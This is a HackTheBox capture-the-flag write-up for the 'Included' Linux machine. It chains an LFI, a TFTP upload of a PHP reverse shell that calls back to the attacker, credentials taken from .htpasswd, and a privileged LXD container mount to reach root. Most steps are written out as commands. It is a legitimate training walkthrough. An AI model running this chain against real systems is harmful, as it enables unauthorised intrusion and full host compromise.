# Included — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Difficulty:** Easy | **OS:** Linux  
**Techniques:** LFI · UDP scan · TFTP upload · LXD privilege escalation  
**Date:** February 17, 2026

---

## Overview

Included is a Linux machine where a chain of individually "weak" vulnerabilities combines into full root access:

1. A web parameter is vulnerable to **LFI (Local File Inclusion)**
2. A **UDP scan** reveals TFTP running without authentication
3. We upload a PHP reverse shell via TFTP, then trigger it via LFI
4. We find credentials in `.htpasswd` and move laterally to user `mike`
5. `mike` is in the **lxd group** — we use a privileged Alpine container to mount the host filesystem and read the root flag

> Key lesson: weak vulnerabilities chained together become critical.

---

## Vulnerabilities found

- **LFI via `?file=` parameter** — reads arbitrary files from the server
- **TFTP misconfiguration** — port 69/UDP, no authentication, allows uploading files to `/var/lib/tftpboot`
- **LFI + TFTP = RCE** — upload shell via TFTP, include it via LFI
- **Cleartext credentials in `.htpasswd`** — password reused for system login
- **LXD group privilege escalation** — members of the `lxd` group can create privileged containers and mount the host filesystem

---

## Steps

### 1. TCP port scan

```bash
nmap -sC -sV 10.129.5.0
```

Result:
```
80/tcp open  http  Apache httpd 2.4.29 (Ubuntu)
```

Only port 80 open. I navigate to `http://10.129.5.0` and notice the URL has a `?file=home.php` parameter — immediately suspicious.

---

### 2. UDP port scan

Always run a UDP scan — it's slower but often reveals hidden services:

```bash
sudo nmap -sU --top-ports 100 10.129.5.0
```

Result:
```
69/udp open|filtered  tftp
```

**TFTP found on port 69/UDP** — a file transfer service with no authentication. ✅

---

### 3. Testing LFI

I test the `?file=` parameter with a path traversal attempt:

```bash
curl 'http://10.129.5.0/?file=/etc/passwd'
```

Output includes:
```
root:x:0:0:root:/root:/bin/bash
mike:x:1000:1000:mike:/home/mike:/bin/bash
tftp:x:110:113:tftp daemon,,,:/var/lib/tftpboot:/usr/sbin/nologin
```

**LFI confirmed!** ✅

Important observations from `/etc/passwd`:
- User `mike` exists — potential lateral movement target
- TFTP stores files in `/var/lib/tftpboot` — this is where my shell will land

---

### 4. Uploading the PHP reverse shell via TFTP

I copy and edit the reverse shell:

```bash
cp /usr/share/webshells/php/php-reverse-shell.php /tmp/shell.php
# Edit: $ip = 'YOUR_VPN_IP'; $port = 4444;
```

I upload it to the target via TFTP:

```bash
tftp 10.129.5.0
tftp> put shell.php
tftp> quit
```

The file is now at `/var/lib/tftpboot/shell.php` on the target.

---

### 5. Starting the listener and triggering the shell

**Terminal 1 — Netcat listener:**
```bash
nc -lvnp 4444
```

**Terminal 2 — Trigger the shell via LFI:**
```bash
curl 'http://10.129.5.0/?file=/var/lib/tftpboot/shell.php'
```

The LFI includes the PHP file, Apache executes it, and the reverse shell connects back. ✅

Shell received as `www-data`.

---

### 6. Shell stabilization

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Press CTRL+Z
stty raw -echo
fg
export TERM=xterm
```

---

### 7. Finding credentials in .htpasswd

I enumerate the web directory — always check for hidden files starting with `.`:

```bash
cd /var/www/html
ls -al
cat .htpasswd
# mike:Sheffield19
```

Credentials found: `mike / Sheffield19` ✅

---

### 8. Lateral movement to mike

```bash
su mike
# Password: Sheffield19
```

Switched to user `mike`. ✅

---

### 9. User flag

```bash
cat /home/mike/user.txt
# USER FLAG OBTAINED ✅
```

---

### 10. Checking group memberships

```bash
id
# uid=1000(mike) gid=1000(mike) groups=1000(mike),108(lxd)
```

`mike` is in the **lxd group** — this is equivalent to root access!

> LXD is a Linux container manager. Members of the `lxd` group can create privileged containers and mount the entire host filesystem inside them.

---

### 11. Building the Alpine image (on Kali)

I need a lightweight container image. Alpine Linux (~4MB) is perfect:

```bash
sudo apt install -y golang-go debootstrap rsync gpg squashfs-tools git
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
sudo bash build-alpine
# Output: alpine-v3.23-x86_64-20260217_1054.tar.gz
```

---

### 12. Transferring the image to the target

**On Kali — serve the file:**
```bash
python3 -m http.server 8000
```

**On the target (mike's shell):**
```bash
cd ~
wget http://YOUR_VPN_IP:8000/alpine-v3.23-x86_64-20260217_1054.tar.gz
```

---

### 13. LXD privilege escalation

**Import the Alpine image:**
```bash
lxc image import alpine-v3.23-x86_64-20260217_1054.tar.gz --alias alpine
lxc image list
# ALIAS: alpine — confirmed ✅
```

**Create a privileged container:**
```bash
lxc init alpine privesc -c security.privileged=true
```

> `security.privileged=true` gives the container all host privileges, including root.

**Mount the entire host filesystem:**
```bash
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true
```

> The host's `/` is now accessible at `/mnt/root` inside the container.

**Start the container and get root shell:**
```bash
lxc start privesc
lxc exec privesc /bin/sh
```

The `~ #` prompt confirms we're root inside the privileged container. ✅

---

### 14. Root flag

The host filesystem is mounted at `/mnt/root`, so the host's `/root` is at `/mnt/root/root`:

```bash
cd /mnt/root/root
cat root.txt
# ROOT FLAG OBTAINED ✅
```

---

## Attack chain summary

```
nmap TCP → port 80 (Apache, ?file= parameter)
nmap UDP → port 69 (TFTP, no auth)
        ↓
LFI confirmed via ?file=/etc/passwd
        ↓
Upload shell.php via TFTP → /var/lib/tftpboot/
        ↓
Trigger via LFI → Reverse shell as www-data
        ↓
Find .htpasswd → mike:Sheffield19
        ↓
su mike → User flag ✅
        ↓
id → mike is in lxd group
        ↓
Build Alpine image on Kali → transfer to target
        ↓
lxc init + security.privileged=true
        ↓
Mount host / → /mnt/root
        ↓
Root shell → Root flag ✅
```

---

## Lessons learned

- **Always run UDP scans** — TFTP on port 69 would have been completely missed with TCP-only scanning
- **LFI + TFTP = RCE** — each vulnerability alone is limited, but combined they give full code execution. Always think about chaining
- **Hidden files matter** — `.htpasswd`, `.bash_history`, `.git` are often overlooked but contain critical information
- **Group memberships = privileges** — `docker`, `lxd`, `sudo` are all essentially root. Always check `id` after getting a shell
- **Defense in depth** — blocking any single step in this chain would have stopped the entire attack

---

## Tools used

| Tool | Purpose |
|------|---------|
| nmap | TCP and UDP port scanning |
| curl | LFI testing, shell trigger |
| tftp | PHP shell upload |
| netcat | Reverse shell listener |
| python3 | Shell TTY upgrade |
| lxc | Container management, privilege escalation |
| wget | File transfer to target |

---

*Writeup by Olga · HackTheBox Starting Point · February 17, 2026*
